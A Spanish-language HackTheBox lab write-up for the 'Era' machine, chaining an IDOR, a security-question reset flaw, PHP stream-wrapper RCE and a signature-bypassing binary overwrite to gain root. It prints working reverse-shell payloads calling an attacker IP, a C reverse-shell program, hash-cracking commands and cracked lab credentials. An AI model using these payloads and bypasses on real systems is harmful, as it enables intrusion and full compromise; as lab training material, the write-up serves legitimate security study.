___
Tags: #htb #era #idor #rce #cron #pspy
___
# Era

## Información General

`Era`es una máquina Linux de dificultad media que presenta un sistema inseguro `PHP`aplicación web junto con un servicio del sistema débilmente protegido. En primer lugar, la enumeración web revela una lógica de autenticación y manipulación de archivos insegura, que puede aprovecharse para obtener una sesión de administrador. Una inspección más detallada del código fuente de la aplicación revela un mecanismo vulnerable de vista previa de archivos que permite la ejecución remota de código a través de `PHP`envoltorios de flujo. Finalmente, al obtener acceso remoto, una tarea programada ejecutada por root revela un binario de monitoreo con un código fácilmente omitido. `ELF`verificación de firma que se puede sobrescribir para lograr un compromiso total del sistema.

**- Dificultad:** Medium <br>
**- Sistema operativo:** Linux <br>
**- Fecha de resolución:** 19/11/2026 <br>
**- Enlace:** [Era](https://app.hackthebox.com/machines/Era)

## Listado de Vulnerabilidades Identificadas

- **IDOR (Insecure Direct Object Reference) en `download.php`**: el parámetro `id` permite enumerar y descargar archivos de otros usuarios sin validar la propiedad ni la autorización sobre el recurso, exponiendo archivos sensibles como `site-backup-30-08-24.zip` y `signing.zip`.

- **Exposición de código fuente, base de datos y material criptográfico en copia de seguridad**: la descarga de `site-backup-30-08-24.zip` revela el código PHP de la aplicación y la base de datos SQLite (`filedb.sqlite`), que contiene hashes de contraseñas (`bcrypt`) y datos de usuarios, mientras que `signing.zip` expone claves y parámetros criptográficos (`key.pem` y `x509.genkey`).

- **Control de acceso roto y lógica de autenticación insegura en `reset.php` y `security_login.php`**: el formulario de actualización de preguntas de seguridad (`reset.php`) permite modificar las respuestas de cualquier usuario arbitrario (incluido `admin_ef01cab31aa`) indicando únicamente el `username` en el cuerpo de la petición, lo que permite iniciar sesión posteriormente mediante `security_login.php` y suplantar la cuenta administrativa.

- **Inyección SQL en `login.php`**: tras comprobar la existencia del usuario, el script concatena directamente `$_POST['username']` sin sentencias preparadas en consultas posteriores (`SELECT user_password ...` y `SELECT user_id ...`).

- **Ejecución remota de código (RCE) mediante envoltorios de flujo en `download.php`**: la funcionalidad beta (`show=true` para `$_SESSION['erauser'] === 1`) permite inyectar un envoltorio de flujo (`format`, como `ssh2.exec://...`) cuando contiene `://`, facilitando la ejecución remota de comandos en el sistema y la obtención de acceso inicial como el usuario `eric`.

- **Permisos débiles y validación de firma ELF omitible en el proceso de monitoreo de `root`**: el usuario `eric` posee permisos de escritura sobre `/opt/AV/periodic-checks/monitor`, binario ejecutado periódicamente por `root` (`UID=0`) tras extraer la sección `.text_sig` y comprobar la cadena `Era Inc.` en un `UTF8STRING`; al reutilizar dicha sección original (`objcopy`) en un binario compilado malicioso, se elude la comprobación y se logra escalada de privilegios a `root`.

## Reconocimiento

**HTB** nos proporciona la ip de la máquina objetivo **10.129.237.233**

### Ping

Dependiendo del resultado podemos deducir si es una máquina linux o window, por ejemplo:

```
ping -c 1 10.129.237.233
```

<p align="center">
<img src="images/Era ping.png" width="600" alt="Resultado de Nmap">
</p>

**Su ttl es 63. Por tanto, es Linux**

## Enumeración

### Escaneo de puertos abiertos

#### Escaneo de puerto TCP

El comando que uso con nmap es:

```
sudo nmap -p- --open -sS -sC -sV --min-rate 2000 -n -Pn 10.129.237.233
```

<p align="center">
<img src="images/Era nmap.png" width="600" alt="Resultado de Nmap">
</p>

| Open port | Service | Version               |
| --------- | ------- | --------------------- |
| 21        | ftp     | vsftpd 3.0.5          |
| 80        | http    | nginx 1.18.0 (Ubuntu) |

### FTP - 21

El servicio FTP no acepta sesiones anonimas.

### Website - 80

Se visita la la pagina web y en el navegador se observa que esta registrado como **era.htb**. Por tanto, el fichero **/etc/hosts** lo anotamos para poder visualizar la pagina. Luego, se encuentra un simple formulario. Todos los apartados nos lleva al mismo sitio de la pagina.

<p align="center">
<img src="images/Era paginaweb.png" width="600" alt="Resultado de Nmap">
</p>

#### Directory Brute Force

Como la pagina web usa paginas HTML estáticas incluiré `-x html` en el comando. Esto último lo podemos visualizar en burpsuite:

<p align="center">
<img src="images/Era html.png" width="600" alt="Resultado de Nmap">
</p>

Se añade `--dont-extract-links` porque simplemente llena la salida con información que no me interesa, y ya he revisado los enlaces en la página. No hay nada interesante en absoluto.

```
feroxbuster -u http://era.htb --dont-extract-links -x html
```

<p align="center">
<img src="images/Era feroxbuster.png" width="600" alt="Resultado de Nmap">
</p>

#### Ataque de fuerza bruta en subdominio

Se realizará un ataque de fuerza bruta de subdominio con el siguiente comando:

```
ffuf -u http://10.129.237.233 -H "Host: FUZZ.era.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -ac
```

<p align="center">
<img src="images/Era file.png" width="600" alt="Resultado de Nmap">
</p>

Se registra el nuevo subdominio en **etc/hosts**

```
10.129.237.233 era.htb file.era.htb
```

### file.era.htb 

Este sitio ofrece almacenamiento de archivos:

<p align="center">
<img src="images/Era subidaarchivos.png" width="600" alt="Resultado de Nmap">
</p>

El botón "Iniciar sesión" lleva a `/login.php` , y los otros tres también redirigen a este enlace. 

<p align="center">
<img src="images/Era signin.png" width="600" alt="Resultado de Nmap">
</p>

#### Feroxbuster

Vuelvo a realizar un ataque de fuerza bruta pero a este nuevo subdominio 

```bash
feroxbuster -u http://file.era.htb/ -x php -C 404
```

<p align="center">
<img src="images/Era registerphphph.png" width="600" alt="Resultado de Nmap">
</p>

Se encuentra el **register.php** en el cual registramos nuevo usuario

<p align="center">
<img src="images/Era register.png" width="600" alt="Resultado de Nmap">
</p>

Una vez creado, se entra dentro de la pagina.

<p align="center">
<img src="images/Era login usuario nuwvo.png" width="600" alt="Resultado de Nmap">
</p>

Esta pagina, nos permite subir imagenes, aparece lo siguiente:

<p align="center">
<img src="images/Era url iamgen.png" width="600" alt="Resultado de Nmap">
</p>

El archivo es accesible en `/download.php` , utilizando un ID de cuatro dígitos como parámetro GET. También está disponible en la página de administración. Al hacer clic en ese enlace, se abre otra página.

<p align="center">
<img src="images/Era idfoto.png" width="600" alt="Resultado de Nmap">
</p>

Si se incrementa el ID en uno, devuelve un mensaje "Archivo no encontrado":

<p align="center">
<img src="images/Era asdkjdas.png" width="600" alt="Resultado de Nmap">
</p>

El panel "Actualizar preguntas de seguridad" incluye un formulario para ello.

<p align="center">
<img src="images/Era gr.png" width="600" alt="Resultado de Nmap">
</p>

Es extraño que solicite un nombre de usuario, ya que este debería estar disponible a través de las cookies del usuario. Sin embargo, aún no conozco ningún nombre de usuario válido. Si actualizo mi perfil, esto implicaría que está utilizando el nombre de usuario introducido y no el de las cookies:

<p align="center">
<img src="images/Era sda.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como eric

### Enumeración archivor - IDOR

Configuraré el script `ffuf` para intentar adivinar los IDs de los archivos, con el objetivo de ver qué ocurre si encuentro un archivo perteneciente a otro usuario

Este comando utiliza **ffuf** para enumerar archivos disponibles en `http://file.era.htb/download.php` probando valores numéricos del **0 al 5100** en el parámetro `id` (donde aparece `FUZZ`, alimentado dinámicamente con `seq 0 5100`), enviando una **cookie de sesión autenticada** (`PHPSESSID`) para mantener el acceso y **filtrando/ocultando las respuestas** que contengan el texto `'File Not Found'`, de modo que en pantalla solo resalten los identificadores que devuelvan un archivo o respuesta válida distinta.

```
ffuf -u http://file.era.htb/download.php?id=FUZZ -H "Cookie: PHPSESSID=gkpa11m99l18o4div7mg58jpvn" -w <( seq 0 5100) -fr 'File Not Found'
```

<p align="center">
<img src="images/Era id foto.png" width="600" alt="Resultado de Nmap">
</p>

Se visita los siguientes archivos encontrados `http://file.era.htb/download.php?id=54`:

<p align="center">
<img src="images/Era backup.png" width="600" alt="Resultado de Nmap">
</p>

y esta pagina `http://file.era.htb/download.php?id=150`:

<p align="center">
<img src="images/Era 150.png" width="600" alt="Resultado de Nmap">
</p>

Descargaré tanto el archivo 54 como el 150, aprovechando una vulnerabilidad IDOR. `signing.zip` tiene dos archivos criptográficos:

<p align="center">
<img src="images/Era asda.png" width="600" alt="Resultado de Nmap">
</p>

Volveré a esto más tarde.

### Código fuente del sitio

El archivo de copia de seguridad del sitio contiene los archivos del sitio.

<p align="center">
<img src="images/Era asdasd.png" width="600" alt="Resultado de Nmap">
</p>

#### Reset.php

Este fragmento HTML/PHP renderiza una interfaz para **actualizar tres respuestas de preguntas de seguridad** enviando los campos `username`, `new_answer1`, `new_answer2` y `new_answer3` por **POST** a `reset.php` (con `autocomplete="off"` y campos obligatorios); si `$error_message` tiene contenido, muestra el mensaje escapado con `htmlspecialchars()` para mitigar XSS reflejado, y si `$operation_successful` es verdadero, muestra un aviso ambiguo (_"If the user exists, answers have been updated — redirecting..."_, que evita confirmar la existencia del usuario) y redirige a `manage.php` tras **1.5 segundos** (`1500` ms) mediante JavaScript.

```bash
<?php
require_once('layout.php');
require_once('functions.global.php');

// Check session validity before outputting anything
if (!isset($_SESSION['eravalid']) || $_SESSION['eravalid'] !== true) {
    header('Location: login.php');
    exit();
}

// Output the page top with sidebar and main content container open
echo deliverTop("Era - Update Security Questions");

// Connect to SQLite3 database
$db = new SQLite3('filedb.sqlite');

// Initialize variables
$error_message = '';
$operation_successful = false;

// Process POST submission
if ($_SERVER["REQUEST_METHOD"] === "POST") {
    $username = trim($_POST['username'] ?? '');
    $new_answer1 = trim($_POST['new_answer1'] ?? '');
    $new_answer2 = trim($_POST['new_answer2'] ?? '');
    $new_answer3 = trim($_POST['new_answer3'] ?? '');

    if ($username === '' || $new_answer1 === '' || $new_answer2 === '' || $new_answer3 === '') {
        $error_message = "All fields are required.";
    } else {
        $query = "UPDATE users SET security_answer1 = ?, security_answer2 = ?, security_answer3 = ? WHERE user_name = ?";
        $stmt = $db->prepare($query);
        $stmt->bindValue(1, $new_answer1, SQLITE3_TEXT);
        $stmt->bindValue(2, $new_answer2, SQLITE3_TEXT);
        $stmt->bindValue(3, $new_answer3, SQLITE3_TEXT);
        $stmt->bindValue(4, $username, SQLITE3_TEXT);

        if ($stmt->execute()) {
            $operation_successful = true;
        } else {
            $error_message = "Error updating security questions. Please try again.";
        }
    }
}
?>

<style>
    /* Container centered inside main-content */
    .container {
        background-color: #fff;
        padding: 2.5rem 2rem;
        border-radius: 12px;
        box-shadow: 0 8px 20px rgba(0, 0, 0, 0.08);
        max-width: 500px;
        width: 100%;
        margin: 2rem auto; /* centers container */
    }

    h2 {
        text-align: center;
        color: #1f2937;
        margin-bottom: 1rem;
        font-size: 1.6rem;
    }

    form {
        display: flex;
        flex-direction: column;
    }

    label {
        font-weight: 500;
        margin-bottom: 0.3rem;
        color: #374151;
    }

    input[type="text"] {
        padding: 0.75rem;
        font-size: 1rem;
        border: 1px solid #d1d5db;
        border-radius: 6px;
        margin-bottom: 1.2rem;
        background-color: #f9fafb;
        transition: border 0.3s ease, box-shadow 0.3s ease;
    }

    input[type="text"]:focus {
        border-color: #3b82f6;
        outline: none;
        box-shadow: 0 0 0 2px rgba(59, 130, 246, 0.3);
        background-color: #fff;
    }

    input[type="submit"] {
        background: linear-gradient(to right, #3b82f6, #2563eb);
        color: #fff;
        padding: 0.9rem;
        font-size: 1.05rem;
        font-weight: 600;
        border: none;
        border-radius: 6px;
        cursor: pointer;
        transition: background 0.3s ease, transform 0.2s ease;
    }

    input[type="submit"]:hover {
        background: linear-gradient(to right, #2563eb, #3b82f6);
        transform: translateY(-1px);
    }

    .error, .success {
        padding: 1rem;
        margin-bottom: 1.2rem;
        border-radius: 6px;
        text-align: center;
        font-weight: 500;
    }

    .error {
        background-color: #fee2e2;
        color: #b91c1c;
        border: 1px solid #fca5a5;
    }

    .success {
        background-color: #d1fae5;
        color: #065f46;
        border: 1px solid #6ee7b7;
    }

    @media (max-width: 500px) {
        .container {
            padding: 2rem 1.2rem;
        }
    }
</style>

<div class="container">
    <h2>Update Security Questions</h2>

    <?php if ($error_message): ?>
        <div class="error"><?= htmlspecialchars($error_message) ?></div>
    <?php endif; ?>

    <?php if ($operation_successful): ?>
        <div id="successMessage" class="success">If the user exists, answers have been updated — redirecting...</div>
        <script>
            setTimeout(() => {
                window.location.href = 'manage.php';
            }, 1500);
        </script>
    <?php endif; ?>

    <form action="reset.php" method="post" autocomplete="off">
        <label for="username">Username</label>
        <input type="text" id="username" name="username" required />

        <label for="new_answer1">New Answer to Security Question 1</label>
        <input type="text" id="new_answer1" name="new_answer1" required />

        <label for="new_answer2">New Answer to Security Question 2</label>
        <input type="text" id="new_answer2" name="new_answer2" required />

        <label for="new_answer3">New Answer to Security Question 3</label>
        <input type="text" id="new_answer3" name="new_answer3" required />

        <input type="submit" value="Update Security Questions" />
    </form>
</div>

</div> <!-- Close main-content -->
</div> <!-- Close wrapper -->
</body>
</html>
```

#### Download.php

Este script en PHP (`download.php`) valida que el parámetro `id` exista y sea numérico para consultar la tabla `files` mediante `contactDB()`; si no encuentra el registro, muestra _"File Not Found"_, y si existe, extrae el nombre del archivo desde `$fetched[0]` y ofrece tres comportamientos: mostrar una vista intermedia con enlace a descarga, forzar la descarga directa con `readfile()` cuando `dl=true`, o ejecutar un modo beta restringido a `$_SESSION['erauser'] === 1` con `show=true` que antepone `$_GET['format']` (si contiene `://`) a la ruta del archivo para abrirlo con `fopen()` y mostrar depuración (`Opening: ...`), aunque en ese bloque hace `echo $file_content` (el recurso/puntero de `fopen`, no el contenido leído) y no valida autorización por propietario del archivo en las descargas normales.

```bash
<?php

require_once('functions.global.php');
require_once('layout.php');

function deliverMiddle_download($title, $subtitle, $content) {
    return '
    <main style="
        display: flex; 
        flex-direction: column; 
        align-items: center; 
        justify-content: center; 
        height: 80vh; 
        text-align: center;
        padding: 2rem;
    ">
        <h1>' . htmlspecialchars($title) . '</h1>
        <p>' . htmlspecialchars($subtitle) . '</p>
        <div>' . $content . '</div>
    </main>
    ';
}


if (!isset($_GET['id'])) {
	header('location: index.php'); // user loaded without requesting file by id
	die();
}

if (!is_numeric($_GET['id'])) {
	header('location: index.php'); // user requested non-numeric (invalid) file id
	die();
}

$reqFile = $_GET['id'];

$fetched = contactDB("SELECT * FROM files WHERE fileid='$reqFile';", 1);

$realFile = (count($fetched) != 0); // Set realFile to true if we found the file id, false if we didn't find it

if (!$realFile) {
	echo deliverTop("Era - Download");

	echo deliverMiddle("File Not Found", "The file you requested doesn't exist on this server", "");

	echo deliverBottom();
} else {
	$fileName = str_replace("files/", "", $fetched[0]);


	// Allow immediate file download
	if ($_GET['dl'] === "true") {

		header('Content-Type: application/octet-stream');
		header("Content-Transfer-Encoding: Binary");
		header("Content-disposition: attachment; filename=\"" .$fileName. "\"");
		readfile($fetched[0]);
	// BETA (Currently only available to the admin) - Showcase file instead of downloading it
	} elseif ($_GET['show'] === "true" && $_SESSION['erauser'] === 1) {
    		$format = isset($_GET['format']) ? $_GET['format'] : '';
    		$file = $fetched[0];

		if (strpos($format, '://') !== false) {
        		$wrapper = $format;
        		header('Content-Type: application/octet-stream');
    		} else {
        		$wrapper = '';
        		header('Content-Type: text/html');
    		}

    		try {
        		$file_content = fopen($wrapper ? $wrapper . $file : $file, 'r');
			$full_path = $wrapper ? $wrapper . $file : $file;
			// Debug Output
			echo "Opening: " . $full_path . "\n";
        		echo $file_content;
    		} catch (Exception $e) {
        		echo "Error reading file: " . $e->getMessage();
    		}


	// Allow simple download
	} else {
		echo deliverTop("Era - Download");
		echo deliverMiddle_download("Your Download Is Ready!", $fileName, '<a href="download.php?id='.$_GET['id'].'&dl=true"><i class="fa fa-download fa-5x"></i></a>');

	}

}


?>
```

#### login.php

Este script en PHP (`login.php`) define una función (`deliverMiddle_login()`) que renderiza la vista estilizada del formulario de inicio de sesión y procesa las credenciales enviadas por **POST** cuando `submitted` es verdadero: extrae `$_POST['username']`, consulta todos los nombres de usuario de la tabla `users` mediante `contactDB()` y comprueba si el usuario existe con `in_array()` (donde, además, si la consulta devuelve un array asociativo en vez de un array plano de _strings_, `in_array()` fallaría aunque el usuario exista); si coincide, consulta `user_password` y `user_id` concatenando `$login_username` directamente en las sentencias SQL (sin sentencias preparadas, lo que abre la puerta a **SQL injection** en esas consultas posteriores si se supera la comprobación inicial), verifica la contraseña con `password_verify()`, establece `$_SESSION['eravalid']` y `$_SESSION['erauser']` para redirigir a `manage.php` si es válida, o muestra _"Invalid username or password."_ escapado con `htmlspecialchars()` en caso contrario.

```
<?php

require_once('functions.global.php');
require_once('layout_login.php');

function deliverMiddle_login($toptext, $formHtml, $bottomtext = '') {
    $middle = '
    <style>
        html, body {
            height: 100%;
            margin: 0;
            font-family: "Segoe UI", Tahoma, Geneva, Verdana, sans-serif;
            background: linear-gradient(135deg, #4a90e2 0%, #50e3c2 100%);
            color: #333;
            -webkit-font-smoothing: antialiased;
            -moz-osx-font-smoothing: grayscale;
        }

        #wrapper {
            height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
            padding: 1rem;
            box-sizing: border-box;
        }

        #main {
            width: 100%;
            max-width: 500px;
            display: flex;
            flex-direction: column;
            align-items: center;
            text-align: center;
        }

        #main header {
            margin-bottom: 2rem;
        }

        #main header h1 {
            font-weight: 700;
            font-size: 2.5rem;
            color: #fff;
            text-shadow: 0 1px 3px rgba(0,0,0,0.3);
            margin: 0;
        }

        .signin-form {
            background: #fff;
            padding: 3rem 2.5rem;
            border-radius: 12px;
            box-shadow: 0 10px 20px rgba(0,0,0,0.1), 0 6px 6px rgba(0,0,0,0.08);
            max-width: 100%;
            width: 100%;
            display: flex;
            flex-direction: column;
            gap: 1.5rem;
            box-sizing: border-box;
        }

        .signin-form:hover {
            box-shadow: 0 15px 25px rgba(0,0,0,0.15), 0 8px 8px rgba(0,0,0,0.12);
        }

        .signin-form input {
            font-size: 1.125rem;
            padding: 0.85rem 1.2rem;
            border-radius: 8px;
            border: 1.8px solid #ddd;
            transition: border-color 0.3s ease, box-shadow 0.3s ease;
            outline-offset: 2px;
            outline-color: transparent;
            width: 100%;
            box-sizing: border-box;
        }

        .signin-form input:focus {
            border-color: #4a90e2;
            box-shadow: 0 0 8px rgba(74, 144, 226, 0.5);
            outline-color: #4a90e2;
        }

        .signin-form .btn.signin-btn {
            background-color: #4a90e2;
            color: white;
            font-weight: 600;
            font-size: 1.125rem;
            padding: 0.9rem 1.2rem;
            border-radius: 10px;
            border: none;
            cursor: pointer;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 0.75rem;
            box-shadow: 0 4px 6px rgba(74,144,226,0.4);
            transition: background-color 0.25s ease, box-shadow 0.25s ease;
            user-select: none;
        }

        .signin-form .btn.signin-btn:hover,
        .signin-form .btn.signin-btn:focus {
            background-color: #357ABD;
            box-shadow: 0 6px 12px rgba(53,122,189,0.6);
            outline: none;
        }

        .signin-form .btn.signin-btn i {
            font-size: 1.3rem;
            text-shadow: 0 1px 2px rgba(0,0,0,0.2);
        }

        @media (max-width: 480px) {
            #main header h1 {
                font-size: 2rem;
            }

            .signin-form {
                padding: 2rem 1.5rem;
                gap: 1rem;
            }
        }
    </style>

    <div id="wrapper">
        <section id="main">
            <header>
                <h1>' . htmlspecialchars($toptext) . '</h1>
            </header>
            ' . $formHtml . '
            ' . $bottomtext . '
        </section>
    </div>
    ';

    return $middle;
}


$error_message = '';

if (isset($_POST['submitted']) && $_POST['submitted'] == true) {

    $login_username = $_POST['username'] ?? '';

    // Verify username exists
    $valid_usernames = contactDB("SELECT user_name FROM users", 0);

    if (!in_array($login_username, $valid_usernames)) {
        $error_message = 'Invalid username or password.';
    } else {
        $relevant_password_hash = contactDB("SELECT user_password FROM users WHERE user_name='$login_username';", 0)[0];
        $relevant_user_id = contactDB("SELECT user_id FROM users WHERE user_name='$login_username';", 0)[0];

        if (password_verify($_POST['password'], $relevant_password_hash)) {
            $_SESSION['eravalid'] = true;
            $_SESSION['erauser'] = $relevant_user_id;
            header('Location: manage.php');
            exit;
        } else {
            $error_message = 'Invalid username or password.';
            $_SESSION['eravalid'] = false;
            $_SESSION['erauser'] = null;
        }
    }
}

echo deliverTop("Era - Sign in");

$error_html = '';
if (!empty($error_message)) {
    $error_html = '<div class="error-message" role="alert" aria-live="assertive" style="color:#b00020; background:#f8d7da; border:1px solid #f5c2c7; padding:12px; border-radius:6px; margin-bottom:1rem; font-weight:600;">' . htmlspecialchars($error_message) . '</div>';
}

echo deliverMiddle_login(
    "Sign In",
    $error_html . '
    <form action="login.php" method="post" class="signin-form" novalidate>
        <input type="hidden" name="submitted" value="true">

        <input type="text" name="username" id="username" placeholder="Username" required autofocus value="' . htmlspecialchars($_POST['username'] ?? '') . '">

        <input type="password" name="password" id="password" placeholder="Password" required>

        <button type="submit" class="btn signin-btn">
            <i class="fas fa-sign-in-alt"></i> Sign In
        </button>
    </form>
    '
);

?>
```

### BBDD

También hay una base de datos SQLite en la copia de seguridad.

```
file filedb.sqlite
```

_filedb.sqlite: SQLite 3.x database, last written using SQLite version 3037002, file counter 93, database pages 5, cookie 0x5, schema 4, UTF-8, version-valid-for 93_

Tiene dos tablas

<p align="center">
<img src="images/Era files y users.png" width="600" alt="Resultado de Nmap">
</p>

### Explotación

`files` tiene un único archivo:

```
select * from files;
```

<p align="center">
<img src="images/Era tabla file.png" width="600" alt="Resultado de Nmap">
</p>

`users` muestra seis usuarios:

```
select * from users;
```

```
1|admin_ef01cab31aa|$2y$10$wDbohsUaezf74d3sMNRPi.o93wDxJqphM2m0VVUp41If6WrYr.QPC 2|eric|$2y$10$S9EOSDqF1RzNUvyVj7OtJ.mskgP1spN3g2dneU.D.ABQLhSV2Qvxm 3|veronica|$2y$10$xQmS7JL8UT4B3jAYK7jsNeZ4I.YqaFFnZNA/2GCxLveQ805kuQGOK 4|yuri|$2b$12$HkRKUdjjOdf2WuTXovkHIOXwVDfSrgCqqHPpE37uWejRqUWqwEL2. 5|john|$2a$10$iccCEz6.5.W2p7CSBOr3ReaOqyNmINMH1LaqeQaL22a1T1V/IddE6 6|ethan|$2a$10$PkV/LAd07ftxVzBHhrpgcOwD3G1omX4Dk2Y56Tv9DpuUV/dh/a1wC
```

<p align="center">
<img src="images/Era usersdadas.png" width="600" alt="Resultado de Nmap">
</p>

El usuario con ID 1 es **admin_ef01cab31aa**.

#### Descifrar hashes

Se guardara en una archivo llamado **hashes.txt**

```
admin_ef01cab31aar:$2y$10$wDbohsUaezf74d3sMNRPi.o93wDxJqphM2m0VVUp41If6WrYr.QPC
eric:$2y$10$S9EOSDqF1RzNUvyVj7OtJ.mskgP1spN3g2dneU.D.ABQLhSV2Qvxm
veronica:$2y$10$xQmS7JL8UT4B3jAYK7jsNeZ4I.YqaFFnZNA/2GCxLveQ805kuQGOK
yuri:$2b$12$HkRKUdjjOdf2WuTXovkHIOXwVDfSrgCqqHPpE37uWejRqUWqwEL2.
john:$2a$10$iccCEz6.5.W2p7CSBOr3ReaOqyNmINMH1LaqeQaL22a1T1V/IddE6
ethan:$2a$10$PkV/LAd07ftxVzBHhrpgcOwD3G1omX4Dk2Y56Tv9DpuUV/dh/a1wC
```

`--user` indica a **hashcat** que el archivo tiene formato `usuario:hash` (no detecta el modo `-m`), y al pasar `rockyou.txt` intentará crackear directamente en vez de identificar el hash.

```
hashcat --user hashes.txt /usr/share/wordlists/rockyou.txt
```

<p align="center">
<img src="images/Era 3200.png" width="600" alt="Resultado de Nmap">
</p>

Usamos el módulo 3200 que es el que funciona.

```
hashcat --user hashes.txt /usr/share/wordlists/rockyou.txt -m 3200

hashcat --user hashes.txt /usr/share/wordlists/rockyou.txt -m 3200 --show
```

Nuevos usuarios conseguido:

**eric**:**america**
**yuri**:**mustang**

<p align="center">
<img src="images/Era yuri.png" width="600" alt="Resultado de Nmap">
</p>

Pruebo estos usuarios en la pagina `Actualizar preguntas de seguridad` me sale que existe el usuario pero luego me aparece que no tiene ningún archivo subido. Por tanto, se me ocurre realizar un ataque de fuerza bruta con un diccionario super pequeño para que me vaya buscando **nombres válidos** 

```
ffuf -d 'username=FUZZ&answer1=dsa&answer2=dsa&answer3=dsa' -u http://file.era.htb/security_login.php -w /usr/share/seclists/Usernames/Names/names.txt -H 'Content-Type: application/x-www-form-urlencoded' -fr 'User not found'
```

<p align="center">
<img src="images/Era nmombres validos.png" width="600" alt="Resultado de Nmap">
</p>

Tras varios intento, no he conseguido nada con estos usuarios, vuelvo otra vez a la pagina **Update Security Questions** y hago lo siguiente:

Esto lo que hará es establecer la cuenta de **admin_ef01cab31aa** con estas respuesta a las preguntas de seguridad

<p align="center">
<img src="images/Era question security.png" width="600" alt="Resultado de Nmap">
</p>

Se visita la siguiente url `http://file.era.htb/security_login.php` y podremos lograr entrar como admin realizando lo siguiente:

<p align="center">
<img src="images/Era login asdjklasld.png" width="600" alt="Resultado de Nmap">
</p>

Se conseguirá lo siguiente:

<p align="center">
<img src="images/Era asddasd.png" width="600" alt="Resultado de Nmap">
</p>

Interceptamos la petición con burp suite y llevamos acabo lo siguiente:

```
GET /download.php?id=3856&show=true&format=ssh2.exec://eric:america@127.0.0.1/bash%20-c%20%27bash%20-i%20%3E%26%20/dev/tcp/10.10.14.157/4050%200%3E%261;true%27
```

<p align="center">
<img src="images/Era cosicas eeeeee.png" width="600" alt="Resultado de Nmap">
</p>

y obtenemos la session de eric 

```
nc -lvnp 4050
```

<p align="center">
<img src="images/Era proasdas.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como root

### Enumeración

Se prepara nuevamente este comando:

```
python3 -m http.server 8000
```

Luego, use este comando para descarga el archivo **pspy64** que sirve para monitorizar procesos en Linux sin necesidad de privilegios de `root`, observando qué comandos, scripts o binarios se ejecutan en el sistema y bajo qué `UID` lo hacen.

```
wget http://10.10.14.157:8000/pspy64

chmod +x pspy64
```

Al ejecutar Psp64, descubrí algunos procesos extraños en funcionamiento.

```
./pspy64
```

Se puede observar que `root` (`UID=0`) ejecuta periódicamente `/root/initiate_monitoring.sh` y `/root/clean_monitor.sh`, los cuales asignan permiso de ejecución (`chmod u+x`) a `/opt/AV/periodic-checks/monitor`, extraen su sección `.text_sig` hacia `text_sig_section.bin` con `objcopy`, la parsean con `openssl asn1parse` y buscan la cadena `Era Inc.` dentro de un `UTF8STRING`: la posibilidad de escalada de privilegios surge si puedes modificar el binario `/opt/AV/periodic-checks/monitor` (por permisos débiles en el archivo `/opt/AV/periodic-checks`) e inyectar un payload a la sección `.text_sig` / el `UTF8STRING` esperado para que el flujo de verificación y ejecución de `root` termine ejecutando código arbitrario.

<p align="center">
<img src="images/Era pspy64.png" width="600" alt="Resultado de Nmap">
</p>

### Escalada de privilegio

#### Explicación del ataque

Todo comienza con una falla de permisos y diseño en un proceso automatizado que corre como `root`: en la captura previa de `pspy` se veía que `root` ejecutaba periódicamente scripts como `/root/initiate_monitoring.sh` y `/root/clean_monitor.sh`, los cuales operaban sobre `/opt/AV/periodic-checks/monitor`. Al tener permisos de escritura en `/opt/AV/periodic-checks/monitor`, el usuario `eric` puede modificar ese binario.

#### POC

A continuación creo el siguiente archivo llamado **revshell.c** que utiliza `system()` para lanzar una _reverse shell_ con `bash` hacia la IP `10.10.14.157` y el puerto `4051`.

```
#include <stdlib.h>

int main() {
    system("/bin/bash -c 'bash -i >& /dev/tcp/10.10.14.157/4051 0>&1'");
    return 0;
}
```

Para que el script de `root` no rechace el binario modificado, se extrae primero la sección `.text_sig` del `monitor` original con `objcopy --dump-section .text_sig=text_sig /opt/AV/periodic-checks/monitor` y luego se inyecta esa misma sección en el nuevo binario compilado (`revshell`) mediante `objcopy --add-section .text_sig=text_sig revshell`. De este modo, cuando el proceso de `root` extrae `.text_sig` a `text_sig_section.bin`, lo analiza con `openssl asn1parse` y comprueba la cadena `Era Inc.` dentro de un `UTF8STRING`, la comprobación pasa porque reutiliza la firma original.

```
wget http://10.10.14.157:8000/revshell.c

gcc revshell.c -o revshell

objcopy --dump-section .text_sig=text_sig /opt/AV/periodic-checks/monitor

objcopy --add-section .text_sig=text_sig revshell

cp revshell monitor 

ls
```

Tras compilarlo con `gcc revshell.c -o revshell`, se sobrescribe `/opt/AV/periodic-checks/monitor` con `cp revshell monitor`. En la terminal de `eric` se comprueba con `ls` que `monitor` ha quedado reemplazado dentro de `/opt/AV/periodic-checks/`

<p align="center">
<img src="images/Era gcc.png" width="600" alt="Resultado de Nmap">
</p>

Finalmente, al tener el listener preparado en la máquina atacante con `nc -lvnp 4051`, el ciclo periódico de `root` vuelve a ejecutarse, asigna permisos de ejecución (`chmod u+x`) a `/opt/AV/periodic-checks/monitor`, supera la validación de `.text_sig` y ejecuta el binario malicioso como `UID=0`.

```
nc -lvnp 4051
```

Eso abre la conexión entrante en el puerto `4051` con privilegios de `root@era`, permitiendo comprobar `uid=0(root)` con `id` y leer `/root/root.txt`.

<p align="center">
<img src="images/Era eoortxt.png" width="600" alt="Resultado de Nmap">
</p>

## Conclusión

La máquina **Era** ejemplifica cómo el encadenamiento de fallos de control de acceso y diseño  (comenzando por un IDOR que expone copias de seguridad con el código fuente y hashes de usuarios, seguido de una actualización de preguntas de seguridad sin validación de propiedad que permite comprometer la cuenta de administrador y un uso inseguro de envoltorios de flujo en PHP para lograr ejecución remota de código) permite obtener acceso inicial, para finalmente escalar privilegios a `root` abusando de permisos de escritura sobre un binario de monitoreo cuya comprobación de firma ELF puede reutilizarse fácilmente.